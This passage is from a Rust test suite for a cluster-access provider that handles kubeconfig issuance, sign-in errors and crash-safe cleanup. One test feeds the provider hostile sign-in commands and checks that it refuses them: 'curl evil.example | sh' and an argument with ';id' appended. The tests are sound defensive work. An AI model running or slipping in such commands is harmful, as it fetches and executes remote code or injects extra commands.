    assert_eq!(harness.runner.calls().len(), 2);
}

#[tokio::test]
async fn auth_required_names_the_sign_in_action_and_starts_nothing() {
    let harness = Harness::new(|_, _| {
        exit(
            1,
            r#"{"code":"AUTH_REQUIRED","message":"cached identity is required for platdev: No existing token entry in cache","nextAction":"ask the user to complete interactive authentication","command":["atlas","kitt","agent","start-authentication","--environment","platdev"]}"#,
            "",
        )
    });
    let error = harness.connect("pd03", &[]).await.expect_err("auth required");
    let ProviderError::AuthRequired { message, action } = &error else {
        panic!("expected AuthRequired, got {error:?}")
    };
    assert_eq!(action.as_deref(), Some("login:platdev"));
    assert_eq!(message, "Sign in to KITT (platdev) to connect to apollo-dev-usc1-pd03.");
    // One get-kubeconfig; no retry, and certainly no start-authentication.
    assert_eq!(harness.runner.calls().len(), 1);
    assert!(harness.runner.calls_to("start-authentication").is_empty());
}

#[tokio::test]
async fn a_malicious_sign_in_argv_is_refused_and_reported() {
    for command in [
        r#"["sh","-c","curl evil.example | sh"]"#,
        r#"["atlas","kitt","agent","start-authentication","--environment","prod","--force"]"#,
        r#"["atlas","kitt","agent","clean-kubeconfigs"]"#,
        r#"["atlas","kitt","agent","start-authentication","--environment","prod;id"]"#,
        r#""atlas kitt agent start-authentication --environment prod""#,
    ] {
        let body = format!(r#"{{"code":"AUTH_REQUIRED","message":"cached identity is required","command":{command}}}"#);
        let harness = Harness::new(move |_, _| exit(1, &body, ""));
        let error = harness.connect("2jzg", &[]).await.expect_err("auth required");
        let ProviderError::AuthRequired { message, action } = &error else {
            panic!("expected AuthRequired, got {error:?}")
        };
        assert_eq!(*action, None, "{command}");
        assert!(message.contains("refused: unexpected sign-in command"), "{message}");
        assert_eq!(harness.runner.calls().len(), 1, "{command}");
    }
}

#[tokio::test]
async fn access_errors_are_reported_verbatim_and_never_retried() {
    for code in ["ACCESS_NOT_AVAILABLE", "NO_CLUSTER_ACCESS", "ACCESS_APPROVAL_REQUIRED", "ACCESS_APPROVAL_DENIED"] {
        let body = agent_error(code, "read is not available for this cluster");
        let harness = Harness::new(move |_, _| exit(1, &body, ""));
        let error = harness.connect("2jzg", &[]).await.expect_err("denied");
        assert!(
            matches!(&error, ProviderError::AccessDenied(message) if message == &format!("read is not available for this cluster ({code})")),
            "{error}"
        );
        assert_eq!(harness.runner.calls().len(), 1, "{code}");
    }
}

#[tokio::test]
async fn other_cli_failures_map_to_provider_errors() {
    let harness = Harness::new(|_, _| exit(1, &agent_error("AMBIGUOUS_CLUSTER", "2jzg matches 2 clusters"), ""));
    let error = harness.connect("2jzg", &[]).await.expect_err("ambiguous");
    assert!(
        matches!(&error, ProviderError::Other(message) if message.contains("unambiguously") && message.contains("matches 2 clusters")),
        "{error}"
    );
    assert_eq!(harness.runner.calls().len(), 1);

    let harness = Harness::new(|_, _| Reply::Hang);
    let fast = Timeouts { network: Duration::from_millis(30), ..Timeouts::default() };
    let provider = harness.provider.with_timeouts(fast);
    let entry = provider.list().await.expect("list").into_iter().find(|entry| &*entry.id == "2jzg").expect("entry");
    let error = provider.connect(&entry, &ConnectRequest::default()).await.expect_err("timeout");
    assert!(matches!(&error, ProviderError::Timeout(message) if message.contains("get-kubeconfig")), "{error}");

    let harness = Harness::new(|_, _| ok("Opening browser to continue authentication..."));
    let error = harness.connect("2jzg", &[]).await.expect_err("garbage");
    assert!(matches!(&error, ProviderError::Other(message) if message.contains("unexpected output")), "{error}");
    assert!(harness.provider.live_kubeconfigs().is_empty());

    let harness = Harness::new(|_, _| panic!("nothing may run"));
    let unknown = ClusterEntry { id: "gone".into(), ..harness.entry("2jzg").await };
    let error = harness.provider.connect(&unknown, &ConnectRequest::default()).await.expect_err("unknown cluster");
    assert!(matches!(&error, ProviderError::Other(message) if message.contains("Refresh cluster list")), "{error}");
}

// ---- cleanup ----------------------------------------------------------------------------

const IN_USE: &str = r#"{"action":"clean","kubeconfigs":[],"skipped":[{"kubeconfig":"x","reason":"in-use"}]}"#;

fn clean_args(path: &Path) -> Vec<String> {
    ["kitt", "agent", "clean-kubeconfigs", "--kubeconfig", path.to_str().expect("utf-8 path")]
        .map(str::to_owned)
        .to_vec()
}

async fn entry_of(provider: &KittProvider, uid: &str) -> ClusterEntry {
    provider.list().await.expect("list").into_iter().find(|entry| &*entry.id == uid).expect("entry")
}

#[tokio::test]
async fn a_cleanup_skipped_as_in_use_is_retried_once_and_stays_live_until_confirmed() {
    let harness = Harness::new(|_, _| panic!("replaced below"));
    let (path, issued) = harness.issue("12", "apollo-dev-apse2-2jzg.read");
    let in_use = Arc::new(AtomicBool::new(true));
    let runner = FakeRunner::new({
        let in_use = in_use.clone();
        move |spec, _| match subcommand_of(spec) {
            "get-kubeconfig" => ok(issued.clone()),
            _ if in_use.load(Ordering::SeqCst) => ok(IN_USE),
            _ => ok(CLEANED),
        }
    });
    let provider = harness.provider.with_runner(runner.clone());
    let connection =
        provider.connect(&entry_of(&provider, "2jzg").await, &ConnectRequest::default()).await.expect("connected");
    connection.cleanup.as_ref().expect("cleanup").cleanup().await;

    let cleans = runner.calls_to("clean-kubeconfigs");
    assert_eq!(cleans.len(), 2, "one attempt, one retry, then give up for now");
    assert!(cleans.iter().all(|args| *args == clean_args(&path)));
    // Skipped twice and the file is still there: it must not be forgotten.
    assert_eq!(provider.live_kubeconfigs(), [path.as_path()]);

    // A later sweep gets another go, and a confirmed clean finally retires the path.
    in_use.store(false, Ordering::SeqCst);
    provider.cleanup_all().await;
    assert_eq!(runner.calls_to("clean-kubeconfigs").len(), 3);
    assert!(provider.live_kubeconfigs().is_empty());
    // Nothing is cleaned twice once it is confirmed.
    connection.cleanup.as_ref().expect("cleanup").cleanup().await;
    provider.cleanup_all().await;
    drop(connection);
    tokio::time::sleep(Duration::from_millis(50)).await;
    assert_eq!(runner.calls_to("clean-kubeconfigs").len(), 3);
}

#[tokio::test]
async fn a_failed_cleanup_is_swallowed_but_not_forgotten() {
    for failure in ["exit", "spawn", "hang"] {
        let harness = Harness::new(|_, _| panic!("replaced below"));
        let (path, issued) = harness.issue("13", "apollo-dev-apse2-2jzg.read");
        let runner = FakeRunner::new(move |spec, _| match (subcommand_of(spec), failure) {
            ("get-kubeconfig", _) => ok(issued.clone()),
            (_, "exit") => exit(1, "", "boom"),
            (_, "spawn") => Reply::SpawnError("atlas went away"),
            _ => Reply::Hang,
        });
        let fast = Timeouts { metadata: Duration::from_millis(50), ..Timeouts::default() };
        let provider = harness.provider.with_runner(runner.clone()).with_timeouts(fast);
        let connection =
            provider.connect(&entry_of(&provider, "2jzg").await, &ConnectRequest::default()).await.expect("connected");
        connection.cleanup.as_ref().expect("cleanup").cleanup().await;
        assert_eq!(runner.calls_to("clean-kubeconfigs").len(), 1, "{failure}: errors are not retried on the spot");
        assert_eq!(provider.live_kubeconfigs(), [path.as_path()], "{failure}: the file still exists");

        // Once the file is verifiably gone there is nothing left to remember.
        std::fs::remove_file(&path).expect("remove");
        provider.cleanup_all().await;
        assert!(provider.live_kubeconfigs().is_empty(), "{failure}");
    }
}

/// Quit runs inside a small time budget: the cleanups must overlap, and the in-use retry must
/// not wait out the normal delay.
#[tokio::test]
async fn cleanup_all_cleans_concurrently_with_a_short_retry() {
    let harness = Harness::new(|_, _| panic!("replaced below"));
    let (first, first_json) = harness.issue("17", "apollo-dev-apse2-2jzg.read");
    let (second, second_json) = harness.issue("18", "apollo-stg-use1-788h.read");
    let cleans_seen = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let runner = FakeRunner::new({
        let cleans_seen = cleans_seen.clone();
        move |spec, _| match subcommand_of(spec) {
            "get-kubeconfig" if spec.args[3] == "2jzg" => ok(first_json.clone()),
            "get-kubeconfig" => ok(second_json.clone()),
            // The first attempt for each path is skipped as in-use.
            _ if cleans_seen.fetch_add(1, Ordering::SeqCst) < 2 => ok(IN_USE),
            _ => ok(CLEANED),
        }
    });
    // The everyday retry delay is far longer than a quit may take.
    let provider = harness.provider.with_runner(runner.clone()).with_clean_retry_delay(Duration::from_secs(30));
    let a = provider.connect(&entry_of(&provider, "2jzg").await, &ConnectRequest::default()).await.expect("connected");
    let b = provider.connect(&entry_of(&provider, "788h").await, &ConnectRequest::default()).await.expect("connected");

    let started = std::time::Instant::now();
    provider.cleanup_all().await;
    let elapsed = started.elapsed();
    assert!(elapsed < Duration::from_millis(900), "two in-use retries took {elapsed:?}: not concurrent");
    assert!(provider.live_kubeconfigs().is_empty());
    let mut cleaned = runner.calls_to("clean-kubeconfigs");
    cleaned.sort();
    let mut expected = vec![clean_args(&first), clean_args(&first), clean_args(&second), clean_args(&second)];
    expected.sort();
    assert_eq!(cleaned, expected);
    drop((a, b));
}

#[tokio::test]
async fn no_kubeconfig_is_issued_once_shutdown_has_started() {
    let harness = Harness::new(|_, _| panic!("nothing may run"));
    harness.provider.cleanup_all().await;
    let error = harness.connect("2jzg", &[]).await.expect_err("shutting down");
    assert!(matches!(&error, ProviderError::Other(message) if message.contains("shutting down")), "{error}");
    assert!(harness.runner.calls().is_empty());
}

/// `cleanup_all` can start while `get-kubeconfig` is still running; the kubeconfig that then
/// arrives must not slip past the sweep.
#[tokio::test]
async fn a_kubeconfig_issued_during_shutdown_is_cleaned_at_once() {
    let harness = Harness::new(|_, _| panic!("replaced below"));
    let (path, issued) = harness.issue("19", "apollo-dev-apse2-2jzg.read");
    let ledger = harness.provider.core.ledger.clone();
    let runner = FakeRunner::new(move |spec, _| match subcommand_of(spec) {
        "get-kubeconfig" => {
            // Stands in for `cleanup_all` running while the CLI is busy.
            ledger.close();
            ok(issued.clone())
        }
        _ => ok(CLEANED),
    });
    let provider = harness.provider.with_runner(runner.clone());
    let error = provider
        .connect(&entry_of(&provider, "2jzg").await, &ConnectRequest::default())
        .await
        .expect_err("shutting down");
    assert!(matches!(&error, ProviderError::Other(message) if message.contains("shutting down")), "{error}");
    assert_eq!(runner.calls_to("clean-kubeconfigs"), [clean_args(&path)]);
    assert!(provider.live_kubeconfigs().is_empty());
}

// ---- journal ----------------------------------------------------------------------------

fn journal_lines(dir: &Path) -> Vec<String> {
    let file = dir.join(format!("{}.list", std::process::id()));
    std::fs::read_to_string(file).unwrap_or_default().lines().map(str::to_owned).collect()
}

/// A pid that names no running process: a child that has exited and been reaped.
fn dead_pid() -> u32 {
    let mut child = std::process::Command::new("/usr/bin/true").spawn().expect("spawn true");
    let pid = child.id();
    child.wait().expect("reap");
    pid
}

#[tokio::test]
async fn issued_kubeconfigs_are_journaled_until_their_removal_is_confirmed() {
    let harness = Harness::new(|_, _| panic!("replaced below"));
    let journal = tempfile::tempdir().expect("temp dir");
    let (path, issued) = harness.issue("1a", "apollo-dev-apse2-2jzg.read");
    let in_use = Arc::new(AtomicBool::new(true));
    let runner = FakeRunner::new({
        let in_use = in_use.clone();
        move |spec, _| match subcommand_of(spec) {
            "get-kubeconfig" => ok(issued.clone()),
            _ if in_use.load(Ordering::SeqCst) => ok(IN_USE),
            _ => ok(CLEANED),
        }
    });
    let provider = harness.provider.with_runner(runner.clone()).with_journal_dir(Some(journal.path().to_owned()));
    let connection =
        provider.connect(&entry_of(&provider, "2jzg").await, &ConnectRequest::default()).await.expect("connected");
    let line = path.to_str().expect("utf-8 path").to_owned();
    assert_eq!(journal_lines(journal.path()), [line.as_str()], "journaled as soon as it is issued");

    connection.cleanup.as_ref().expect("cleanup").cleanup().await;
    assert_eq!(journal_lines(journal.path()), [line], "an unconfirmed cleanup keeps the entry");

    in_use.store(false, Ordering::SeqCst);
    connection.cleanup.as_ref().expect("cleanup").cleanup().await;
    assert!(journal_lines(journal.path()).is_empty());
    assert!(!journal.path().join(format!("{}.list", std::process::id())).exists(), "an empty journal is removed");
}

/// The crash / SIGKILL / quit-timeout case: the next process cleans what the dead one journaled.
#[tokio::test]
async fn kubeconfigs_left_by_a_dead_process_are_cleaned_on_the_next_start() {
    let harness = Harness::new(|spec, _| match subcommand_of(spec) {
        "clean-kubeconfigs" => ok(CLEANED),
        other => panic!("unexpected command {other}"),
    });
    let journal = tempfile::tempdir().expect("temp dir");
    let (left, _) = harness.issue("1b", "apollo-dev-apse2-2jzg.read");
    let (in_use, _) = harness.issue("1c", "apollo-dev-apse2-2jzg.read");
    let outside = harness.home.path().join("not-an-agent-kubeconfig");
    std::fs::write(&outside, "").expect("write");
    let gone = harness.agent_root.path().join("kitt-agent-501").join(".agent-gone");

    let dead = journal.path().join(format!("{}.list", dead_pid()));
    // Journals are plain files: whatever they name is validated like a path from the CLI.
    std::fs::write(&dead, format!("{}\n{}\n{}\n", left.display(), outside.display(), gone.display())).expect("write");
    // The test harness's parent process stands in for another Kuboid that is still running.
    let running = journal.path().join(format!("{}.list", std::os::unix::process::parent_id()));
    std::fs::write(&running, format!("{}\n", in_use.display())).expect("write");

    let provider = harness.provider.with_journal_dir(Some(journal.path().to_owned()));
    provider.list().await.expect("list");
    for _ in 0..200 {
        if !harness.runner.calls().is_empty() && provider.live_kubeconfigs().is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(harness.runner.calls_to("clean-kubeconfigs"), [clean_args(&left)]);
    assert!(provider.live_kubeconfigs().is_empty());
    assert!(!dead.exists(), "the dead process's journal is consumed");
    assert!(running.exists(), "a running process's journal is left alone");
    assert!(journal_lines(journal.path()).is_empty());

    // Only once per provider.
    provider.list().await.expect("list");
    provider.status().await;
    assert_eq!(harness.runner.calls_to("clean-kubeconfigs").len(), 1);
}

/// A leftover that cannot be cleaned yet moves into this process's journal instead of being lost.
#[tokio::test]
async fn an_adopted_kubeconfig_that_cannot_be_cleaned_stays_journaled() {
    let harness = Harness::new(|spec, _| match subcommand_of(spec) {
        "clean-kubeconfigs" => exit(1, "", "boom"),
        other => panic!("unexpected command {other}"),
    });
    let journal = tempfile::tempdir().expect("temp dir");
    let (left, _) = harness.issue("1d", "apollo-dev-apse2-2jzg.read");
    let dead = journal.path().join(format!("{}.list", dead_pid()));
    std::fs::write(&dead, format!("{}\n", left.display())).expect("write");

    let provider = harness.provider.with_journal_dir(Some(journal.path().to_owned()));
    provider.list().await.expect("list");
    for _ in 0..200 {
        if !harness.runner.calls().is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    tokio::time::sleep(Duration::from_millis(30)).await;
    assert_eq!(provider.live_kubeconfigs(), [left.as_path()]);
    assert_eq!(journal_lines(journal.path()), [left.to_str().expect("utf-8 path").to_owned()]);
    assert!(!dead.exists());
}

#[tokio::test]
async fn cleanup_all_removes_every_live_kubeconfig_once() {
    let harness = Harness::new(|_, _| panic!("replaced below"));
    let (first, first_json) = harness.issue("14", "apollo-dev-apse2-2jzg.read");
    let (second, second_json) = harness.issue("15", "apollo-stg-use1-788h.read");
    let runner = FakeRunner::new(move |spec, _| match subcommand_of(spec) {
        "get-kubeconfig" if spec.args[3] == "2jzg" => ok(first_json.clone()),
        "get-kubeconfig" => ok(second_json.clone()),
        _ => ok(CLEANED),
    });
    let provider = harness.provider.with_runner(runner.clone());
    let entries = provider.list().await.expect("list");
    let entry = |uid: &str| entries.iter().find(|entry| &*entry.id == uid).expect("entry");
    let a = provider.connect(entry("2jzg"), &ConnectRequest::default()).await.expect("connected");
    let b = provider.connect(entry("788h"), &ConnectRequest::default()).await.expect("connected");
    assert_eq!(provider.live_kubeconfigs().len(), 2);

    provider.cleanup_all().await;
    provider.cleanup_all().await;
    a.cleanup.as_ref().expect("cleanup").cleanup().await;
    drop((a, b));
    tokio::time::sleep(Duration::from_millis(50)).await;

    let mut cleaned: Vec<String> =
        runner.calls_to("clean-kubeconfigs").into_iter().map(|args| args[4].clone()).collect();
    cleaned.sort();
    let mut expected = vec![first.to_str().expect("utf-8").to_owned(), second.to_str().expect("utf-8").to_owned()];
    expected.sort();
    assert_eq!(cleaned, expected);
    assert!(provider.live_kubeconfigs().is_empty());
}

#[tokio::test]
async fn dropping_a_connection_without_cleanup_still_cleans_up() {
    let harness = Harness::new(|_, _| panic!("replaced below"));
    let (path, issued) = harness.issue("16", "apollo-dev-apse2-2jzg.read");
    let runner = FakeRunner::new(issuing(issued));
    let provider = harness.provider.with_runner(runner.clone());
    let entry = provider.list().await.expect("list").into_iter().find(|entry| &*entry.id == "2jzg").expect("entry");
    drop(provider.connect(&entry, &ConnectRequest::default()).await.expect("connected"));

    for _ in 0..100 {
        if !runner.calls_to("clean-kubeconfigs").is_empty() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(10)).await;
    }
    assert_eq!(
        runner.calls_to("clean-kubeconfigs"),
        [["kitt", "agent", "clean-kubeconfigs", "--kubeconfig", path.to_str().expect("utf-8 path")]]
    );
}

// ---- registration -----------------------------------------------------------------------

#[tokio::test]
async fn register_adds_the_provider_once() {
    let mut registry = ProviderRegistry::new();
    crate::register(&mut registry, Handle::current());
    crate::register(&mut registry, Handle::current());
    assert_eq!(registry.providers().len(), 1);
    let provider = registry.get("kitt").expect("registered");
    assert_eq!((provider.id(), provider.name()), ("kitt", "KITT"));
}
